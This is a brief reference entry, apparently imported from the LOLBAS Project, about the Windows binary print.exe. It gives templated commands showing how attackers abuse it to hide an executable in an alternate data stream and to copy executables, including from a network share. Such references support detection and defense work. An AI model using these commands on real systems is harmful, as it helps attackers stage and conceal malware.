---
title: "Print.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, copy]
---
# Print.exe

Used by Windows to send files to the printer

## How attackers use it
- **ADS** (T1564.004): Copy file.exe into the Alternate Data Stream (ADS) of file.txt.
  `print /D:{PATH_ABSOLUTE}:file.exe {PATH_ABSOLUTE:.exe}`
- **Copy** (T1105): Copy file from source to destination
  `print /D:{PATH_ABSOLUTE:.dest.exe} {PATH_ABSOLUTE:.source.exe}`
- **Copy** (T1105): Copy File.exe from a network share to the target c:\OutFolder\outfile.exe.
  `print /D:{PATH_ABSOLUTE:.dest.exe} {PATH_SMB:.source.exe}`

## Normal locations
- `C:\Windows\System32\print.exe`
- `C:\Windows\SysWOW64\print.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
